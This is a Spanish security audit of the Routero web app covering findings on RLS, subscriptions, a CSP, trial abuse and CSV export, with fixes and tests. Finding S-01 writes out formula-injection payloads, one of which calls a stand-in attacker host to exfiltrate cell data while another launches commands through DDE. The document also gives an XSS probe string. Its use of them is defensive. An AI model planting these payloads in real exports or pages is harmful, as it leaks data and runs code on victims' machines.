# Revisión de seguridad de Routero — 23 nov 2026

Alcance: lo que entró del PR #29 al #39 (accesibilidad, bases de camiones, suscripciones y panel del operador, planes de membresía, vista de facturación, eliminar cuenta, importar piloto, personalización de la ruta, inglés/i18n) y la base de seguridad del servidor (migraciones `20261116…` a `20261121000800`, función Edge `eliminar-cuenta`, cliente JS). Base: `main` en `e9149b4`. Rama de las correcciones: `seguridad-revision-1123`.

Método: se aplicaron todas las migraciones de Routero a un PostgreSQL desechable y se consultó el catálogo (RLS, políticas, grants, `search_path`); se llamaron las RPC como atacante (dueño de otra empresa, usuario sin empresa, vendedor, chofer, operador); se leyó el código de cada pantalla que arma HTML; y se corrió una sonda de navegador (Chrome) que llena de `"'><img src=x onerror=…>` todos los textos libres (clientes, productos, ventas, pagos, configuración, vendedores, zonas, categorías, vocabulario personalizado) y recorre 18 rutas. Nada se probó contra el Supabase real.

## Resumen

| # | Gravedad | Hallazgo | Estado |
|---|---|---|---|
| S-01 | Media | Inyección de fórmulas en los CSV exportados | Corregido en la rama |
| S-02 | Media | Numeración (`contadores_iniciar`) ignora el solo lectura del plan | Corregido en la rama |
| S-03 | Media | Prueba gratis renovable creando y borrando empresas | Corregido en la rama `prueba-unica-csp` |
| S-04 | Media | Sin Content-Security-Policy (defensa en profundidad contra XSS) | Corregido en la rama `prueba-unica-csp` |
| S-05 | Baja | La personalización de la ruta del chofer solo oculta en pantalla | Pendiente (aviso a la persona usuaria) |
| S-06 | Baja | Funciones auxiliares de `routero_private` ejecutables por `authenticated` | Pendiente (verificar esquemas expuestos) |
| S-07 | Baja | `routero_guardar_marca` no valida tipos ni largos por campo | Pendiente (propuesta) |
| S-08 | Baja | Empresas anteriores al plan quedan en "prueba" sin fecha de vencimiento | Pendiente (acción del operador) |
| S-09 | Baja | Funciones del plan: módulos que solo se aplican en pantalla | Pendiente (documentar) |
| S-10 | Baja | Nombres de vendedor/chofer del panel salen de metadatos que edita el propio usuario | Pendiente (propuesta) |
| S-11 | Baja | Token del worker de borrado se compara sin tiempo constante | Pendiente (propuesta) |
| S-12 | Informativo | Fotos de La Popular (300 archivos) y URL del piloto en lo publicado | Decisión documentada; sin cambios |
| S-13 | Informativo | `routero_politica_borrado()` ejecutable por anónimos | Intencional; sin cambios |

No se encontró: tablas con `empresa_id` sin RLS en `public`, RPC `SECURITY DEFINER` sin `search_path` fijo, RPC de otra empresa que responda a un ajeno, escalada de permisos por perfil, cambio de plan/prueba por el dueño, borrar a otra persona u otra empresa, XSS por datos de usuario, ni claves secretas en el repositorio. Detalle en "Lo que se verificó y está bien".

---

## S-01 · Inyección de fórmulas en CSV — Media — CORREGIDO

- **Dónde:** `js/02-util.js` `escribirCSV` (usada por Configuración → Exportar CSV, `js/28-config.js:579`; faltantes de inventario, `js/25-inventario.js:215`; historial del piloto, `js/29-traer-piloto.js:582`).
- **Ataque:** un vendedor con `clientes:editar` crea un cliente llamado `=HYPERLINK("http://atacante.example/?x="&A1,"Ver")` (o `+cmd|' /C calc'!A0`, `-2+3+cmd|…`, `@SUM(…)`) o lo escribe en una nota o dirección. El dueño exporta clientes/ventas a CSV y lo abre en Excel o Sheets: la celda se ejecuta como fórmula (exfiltra celdas vecinas, abre enlaces, en Excel de escritorio puede lanzar DDE). Es una escalada de un rol bajo al equipo del dueño.
- **Corrección:** `celdaSegura()` antepone una comilla simple a toda celda que empiece con `= + - @`, tabulador o retorno, salvo números y teléfonos (solo dígitos, espacios, paréntesis y guiones, con `+`/`-` inicial). El envío a Google Sheets (`integraciones/sheets.js:125`) ya usa `valueInputOption=RAW`, así que no se veía afectado.
- **Prueba:** `pruebas/prueba_logica.js`, "CSV: una celda que empieza con = + - @ no se ejecuta como fórmula". Verificado que falla sin el arreglo.

## S-02 · La numeración ignora el solo lectura del plan — Media — CORREGIDO

- **Dónde:** `supabase/migrations/20261118000200_routero_catalogo_chofer.sql:372` (`contadores_iniciar`); el guardián de plan de `20261121000600_routero_suscripciones.sql` es un disparador por tabla y esta función escribe en `routero_private.contadores` y `routero_private.auditoria`, que no lo tienen.
- **Ataque:** una empresa suspendida, cancelada o vencida (por falta de pago o por abuso) conserva "solo lectura aplicado en servidor" salvo para este endpoint: el dueño llama `routero_contadores_iniciar(empresa, 500000, 500000)` y cambia la numeración de tickets y recibos. Demostrado: con la empresa en `suspendida`, `guardar_marca` falla con `P0402` y `contadores_iniciar` responde `aplicada`.
- **Corrección:** `20261123000100_routero_seguridad.sql` envuelve la función vigente (la original pasa a `contadores_iniciar_sin_plan`, sin grants): primero `exigir_permiso(config:numeracion)` (un ajeno recibe `42501` y no deja ni cupo de dispositivo), luego `comprobar_suscripcion` (`P0402`). `service_role` sigue pudiendo en cualquier empresa.
- **Prueba:** `routero-v1/pruebas_seguridad.sql` (enganchada en `pruebas/sql.sh`, base `lp_pers`): falla sin la migración con "NO FALLO", pasa con ella.

## S-03 · Prueba gratis renovable — Media — CORREGIDO (rama `prueba-unica-csp`)

- **Dónde:** `supabase/migrations/20261119000100_routero_perfiles.sql:1308` (`crear_empresa`: tope de 5 empresas **vivas** por creador) + `20261121000700_routero_planes_membresia.sql:37` (cada empresa nueva trae 14 días) + `20261121000400_routero_eliminar_cuenta.sql` (el dueño puede borrar su empresa).
- **Ataque:** crear empresa → usar 14 días → "Eliminar empresa" → crear otra: pruebas indefinidas sin pasar nunca al plan de pago, y sin límite si se usan varios correos (el registro no exige más que un correo; si Supabase Auth no exige confirmación, ni siquiera correos reales).
- **Corrección (decisión de Matías: una prueba por cuenta de por vida y máximo 2 por IP cada 180 días):** `20261123000300_routero_prueba_unica.sql`. `crear_empresa` consulta `routero_private.pruebas_usadas` (solo huellas SHA-256 con sal generada en la base, sin claves foráneas: no se borra al eliminar empresa o cuenta; la huella de IP se anula a los 180 días). Sin prueba, la empresa nace `vencida` (solo lectura, `P0402`) con `prueba_negada = 'cuenta'|'ip'` y "My plan" lo explica. Sin cabecera de IP, con IP privada, inválida o sin la sal `sal_ip`, no se bloquea por IP. El operador concede o extiende con `routero_operador_cambiar` como antes. Pruebas: `routero-v1/pruebas_prueba_unica.sql`, `pruebas/prueba_sin_prueba.js`. Retención declarada en `legal/privacidad.md` y `ELIMINAR_CUENTA.md`. **No cubierto:** una persona que elimina su cuenta y se registra de nuevo con otro id recibe otra prueba (solo la frena el límite por IP); frenarlo exigiría guardar también una huella del correo (decisión de Matías). Debe confirmarse en routero-pruebas qué cabecera de IP llega de verdad (`cf-connecting-ip`, `x-real-ip`, `x-forwarded-for`).
- **Propuesta original (superada):** tabla privada append-only `routero_private.pruebas_usadas(usuario_id, correo_normalizado, empresa_id, creada_en)` que `crear_empresa` consulta (p. ej. una prueba por correo confirmado cada 12 meses; empresas nuevas del mismo creador heredan la fecha de fin de la anterior); exigir correo confirmado para crear empresa; revisar en Auth: confirmación de correo obligatoria y límite de registros por IP.

## S-04 · Sin Content-Security-Policy — Media (defensa en profundidad) — CORREGIDO (rama `prueba-unica-csp`)

- **Dónde:** `netlify.toml:10-14` (solo `nosniff`, `Referrer-Policy`, `Permissions-Policy`). No hay CSP, ni `frame-ancestors`.
- **Riesgo:** el cliente escapa bien (ver abajo), pero un solo `innerHTML` futuro sin `esc()` sería XSS almacenado entre roles (vendedor → dueño → operador). Un CSP convierte ese error en inofensivo: bloquea los atributos `onerror=`/`onclick=` inyectados y los scripts ajenos.
- **Corrección:** `netlify.toml` lleva ahora una CSP estricta y las demás cabeceras (ver el comentario del archivo): `script-src 'self'` SIN 'unsafe-inline' ni hashes (el único script en línea pasó a `js/00-splash.js`; se quitó el único `onsubmit=` en línea; la hoja de impresión del recibo ya no escribe un `<script>`; `fetch(data:)` se cambió por una conversión local a Blob), `frame-ancestors 'none'`, `object-src 'none'`, `base-uri`/`form-action 'self'`, `connect-src` solo Supabase, HSTS, `nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy` mínima. **Excepción documentada:** `style-src` conserva 'unsafe-inline' (~110 atributos `style=` en plantillas, el `<style>` de la vista previa y las hojas de impresión); un estilo inyectado no ejecuta código. Pruebas: `pruebas/prueba_csp.js` (política y código), `pruebas/e2e_csp.py` (Chrome sobre dist/sitio con las cabeceras reales: arranque, service worker, registro, fotos, POS, impresión, 0 violaciones) y `herramientas/verificar-sitio-publicado.js` en CI (S-12: sin clave ni URL del piloto, sin source maps ni archivos internos). Propuesta original, conservada abajo: `Content-Security-Policy: default-src 'self'; script-src 'self' 'sha256-<hash del único <script> en línea de index.html:101>'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob: https://*.supabase.co; connect-src 'self' https://*.supabase.co wss://*.supabase.co; worker-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'`. Probarlo en una vista previa de Netlify con `Content-Security-Policy-Report-Only` primero y correr `e2e*.py` contra esa URL (no se aplicó aquí porque `pruebas/e2e_iframe.py` y el empaquetado nativo dependen de cómo se enmarca la app y no se pudo validar sin publicar). Para enmarcado: decidir `frame-ancestors 'self'` o la lista de orígenes permitidos.

## S-05 · La vista del chofer es solo pantalla — Baja — PENDIENTE

- **Dónde:** `js/26-entregas.js:74` (`campoRuta`) y `supabase/migrations/20261121000100_routero_personalizacion_ruta.sql`.
- **Qué pasa:** el dueño puede apagar teléfono, saldo, productos o notas para el chofer. Es presentación: las políticas `clientes`/`ventas`/`pagos` (`chofer_ve_cliente`, `chofer_ve_venta`, `alcanza_venta`) entregan la ficha completa de los clientes de sus paradas por la API. Un chofer con las herramientas del navegador ve el saldo y el teléfono "ocultos".
- **Propuesta:** decirlo en el texto de la opción ("solo cambia lo que se muestra"); si debe ser control de acceso, hacerlo en `cambios_desde` y en las políticas (quitar claves de `datos`) según `vistas.ruta.campos`.

## S-06 · Auxiliares de `routero_private` ejecutables por `authenticated` — Baja — PENDIENTE / no verificable

- **Dónde:** p. ej. `es_chofer(empresa, usuario)` (`20261119000100_routero_perfiles.sql:284`), `zona_empresa(empresa)` (`:218`), `hoy_empresa`, `permisos_de`. Son `SECURITY DEFINER` y necesitan `EXECUTE` para las políticas RLS.
- **Riesgo:** si el esquema `routero_private` estuviera en "Exposed schemas" del panel de Supabase, cualquiera con sesión podría preguntar si un `usuario` es chofer activo de una `empresa` ajena o leer la zona horaria de otra empresa. Con solo `public` expuesto (configuración por defecto) no es alcanzable.
- **Qué hacer:** confirmar en Supabase → Settings → API que "Exposed schemas" sea solo `public` (no se puede ver desde el repositorio: `supabase/config.toml` no lo fija). Opcional: añadir `if not routero_private.es_miembro(p_empresa) then return null/false` a esas funciones.

## S-07 · `routero_guardar_marca` valida poco — Baja — PENDIENTE

- **Dónde:** `supabase/migrations/20261119000100_routero_perfiles.sql:1418`: solo comprueba las claves y 300 000 caracteres en total.
- **Ataque (limitado):** quien tenga `config:empresa` puede guardar `nombre` de 250 000 caracteres, objetos anidados o `colorPrincipal` arbitrario, que viajan a todos los dispositivos de la empresa. El cliente lo neutraliza (`hexValido`, logo solo `data:image/png|jpeg`, todo con `esc()`), por eso es baja.
- **Propuesta:** validar en el servidor lo mismo que el cliente: textos ≤ 120–200, colores `^#[0-9a-fA-F]{6}$`, `logo` vacío o `^data:image/(png|jpeg);base64,[A-Za-z0-9+/=]+$`, `logoEnRecibo` booleano.

## S-08 · Empresas previas al plan sin fecha de prueba — Baja — PENDIENTE (operador)

- **Dónde:** `20261121000600_routero_suscripciones.sql:74` (alta de `suscripciones` para empresas existentes, `fin_prueba` nulo) y `20261121000700…:37` (el valor por omisión de 14 días solo rige para empresas nuevas).
- **Efecto:** una empresa creada antes del 21 nov queda en estado `prueba` con `fin_prueba` nulo y nunca vence. Está dicho en la migración; conviene fijarles fecha desde el panel del operador (`routero_operador_cambiar`).

## S-09 · Módulos del plan que solo existen en pantalla — Baja — PENDIENTE (documentar)

- **Dónde:** `routero_private.guardar_limites_plan` y `exigir_permiso` (`20261121000600…`) aplican en servidor `entregas`, `cobros`, `camiones`, `fotos`, `reportes`, `inventario` y `sheets`. `impuestos`, `pedidoMinimo`, `preciosCliente`, `cotizaciones`, `impresion`, `zonas`, `importar` y `bloquearSinExistencias` no tienen contraparte en el servidor (son comportamiento del cliente).
- **Efecto:** el plan Esencial no ofrece `zonas`; quien manipule el cliente puede usar la función igual. Hoy no cuesta nada al negocio, pero no debe venderse como límite duro. Si alguna se vuelve de pago, hay que enforzarla en servidor.

## S-10 · Nombres del panel editables por el propio usuario — Baja — PENDIENTE

- **Dónde:** `supabase/migrations/20261121000200_routero_panel.sql:54,76`: `nombre` sale de `auth.users.raw_user_meta_data->>'nombre'`, que cada persona puede cambiar con `auth.updateUser`, sin largo máximo.
- **Efecto:** un vendedor puede llamarse como otro (o con 100 000 caracteres) y confundir el panel del dueño; las cifras siguen agrupadas por UUID. **Propuesta:** `left(nombre, 80)` y mostrar también el correo o el prefijo del UUID.

## S-11 · Comparación del token del worker — Baja — PENDIENTE

- **Dónde:** `supabase/functions/_shared/borrado.mjs:62` (`!==`). **Propuesta:** comparación de tiempo constante (`crypto.subtle.timingSafeEqual` o comparar huellas SHA-256) y límite de intentos. El riesgo real es bajo (token largo aleatorio, solo `procesar`), pero el secreto protege el borrado de datos.

## S-12 · Lo publicado — Informativo

- La semilla publicada es neutra (`herramientas/semilla-privada.js`): se armó el sitio como lo hace Netlify y no hay clientes, precios, productos, teléfonos ni correos de La Popular; solo el cliente genérico y `routero.support@gmail.com`. El único dato personal publicado es el del operador en los documentos legales (nombre y dirección postal de Camden), intencional.
- Se publican 300 fotos de producto con nombre legible (`datos-empresas/la-popular/fotos/V-agua-deer-park-…webp`): revelan el surtido de La Popular (no precios) y salen de catálogos de proveedores. Está documentado en `datos-empresas/la-popular/LEEME.md`; si el surtido es confidencial, subirlas a Storage privado como las de cualquier empresa.
- `js/supabase-config.js:2` lleva la URL y la clave *publishable* del proyecto del piloto, y `dist/index.html` (archivo único) las conserva; el sitio de Netlify y la app nativa las reemplazan por `LP_SUPABASE = null` (`herramientas/sitio-con-login.js`, verificado). Si algún día se publica `dist/index.html` tal cual, apuntaría al piloto. No hay claves secretas en el árbol ni en el historial reciente (se buscó `service_role`, `sb_secret`, JWT, llaves privadas y tokens).
- No se pudo comprobar si el repositorio `VBonsai7/routero` es privado (la API de GitHub está limitada en esta sesión). Los datos de La Popular viven en el repositorio (`js/00-datos-semilla.js`, `datos/`), así que debe ser privado.

## S-13 · `routero_politica_borrado()` para anónimos — Informativo

`20261121000400_routero_eliminar_cuenta.sql:251` la concede a `anon` a propósito (la página pública `legal/eliminar-cuenta.html` muestra los días de conservación). Solo devuelve días y fundamento. Es la única función ejecutable por `anon`.

---

## Lo que se verificó y está bien

1. **RLS.** Todas las tablas de `public` (`bases`, `camiones`, `clientes`, `config`, `empresas`, `legal_*`, `lineas_venta`, `membresias`, `movimientos`, `pagos`, `paradas`, `perfiles`, `productos`, `routero_senal`, `rutas`, `variantes`, `ventas`) tienen RLS y una política de lectura filtrada por permiso/empresa; `authenticated` solo tiene `SELECT` (toda escritura va por RPC). Las tablas de `routero_private` no tienen RLS pero tampoco ningún grant para `anon`/`authenticated` (comprobado con `information_schema.role_table_grants`); las nuevas de suscripciones sí tienen RLS activado además. Claves foráneas compuestas `(empresa_id, id)` en todas las relaciones entre tablas del negocio: no se puede apuntar a una fila de otra empresa.
2. **`SECURITY DEFINER`.** 0 funciones sin `search_path` fijo en `public` y `routero_private`. `anon` solo ejecuta `routero_politica_borrado`. Las funciones del worker de borrado (`routero_borrado_*`) son solo `service_role`.
3. **Aislamiento entre empresas.** Sonda automática (ahora prueba permanente en `pruebas_seguridad.sql`): cada `public.routero_*(p_empresa, …)` llamada como dueño de otra empresa y como usuario sin empresa no responde nada (solo `routero_personalizacion` devuelve `null`).
4. **Permisos por perfil.** Las RPC usan `exigir_permiso`/`exigir_alguno`/`puede` (no el nombre del rol). Precio especial exige `catalogo:editar`; cambiar precio o descuento exige `venta:cambiar_precio`; el costo solo viaja con `costos:ver`; `exigir_no_escalar` impide asignar perfiles con más permisos de los propios.
5. **Suscripciones.** `routero_private.operadores`, `suscripciones`, `planes`, historial, pagos y dispositivos sin grants ni políticas para `authenticated`; todas las `routero_operador_*` exigen `es_operador()`; el dueño solo ve `routero_mi_plan` y el catálogo; estados vencida/suspendida/cancelada = `P0402` por disparador en todas las tablas de negocio, Storage incluido (`routero_fotos_plan`); límites de usuarios, dispositivos y módulos aplicados en servidor.
6. **Eliminar cuenta/empresa.** Solo opera sobre `auth.uid()`; la empresa solo la borra su creador con `equipo:gestionar`; la cuenta no borra empresas que tengan otras personas, exige que quede otra persona con `equipo:gestionar` y `perfiles:editar` (o traspasa la propiedad) y no deja empresas huérfanas; la función Edge verifica el JWT con `getUser`, y `procesar` exige un secreto aparte.
7. **Storage.** Ruta de foto validada por expresión regular con empresa/entidad/id; lectura solo para miembros activos; escritura con `catalogo:editar` y plan; sin borrar ni sobrescribir; `anon` sin acceso.
8. **Cliente.** Sonda de navegador con cargas XSS en todos los campos libres y en el vocabulario personalizado (con comillas): 0 ejecuciones en 18 rutas (inicio, POS, ventas, clientes, catálogo, inventario, entregas, pagos, configuración, lista, panel, plan, cuenta, importadores, detalle de venta, de cliente y recibo). Revisión de las pantallas que reciben datos del servidor (equipo, perfiles, operador, facturación, bases, panel, marca, login/invitación): todo pasa por `esc()` o `textContent`; `LP.t` con parámetros nunca se inserta como HTML sin escapar; el recibo (`recibo.js`) escapa cada renglón; los enlaces `tel:`/WhatsApp/mapa se arman con dígitos y `encodeURIComponent`; la marca valida color y logo.

## Lo que no se pudo verificar

- Ajustes de Supabase Auth (confirmación de correo, longitud de contraseña, protección contra contraseñas filtradas, límites de registro y de intentos), "Exposed schemas" y la política de red: no están en el repositorio.
- Visibilidad del repositorio en GitHub.
- Comportamiento en el Supabase real (todo se probó en PostgreSQL 16 desechable con el `auth` simulado de `routero-v1/boot.sql`; los claims JWT, p. ej. `session_id`, son los que se simulan).
- La función Edge se revisó por lectura; no se desplegó ni se ejecutó con Deno.
- `app-nativa/` y `codemagic.yaml` no se tocaron ni se auditaron más allá de leer cómo arman el sitio.
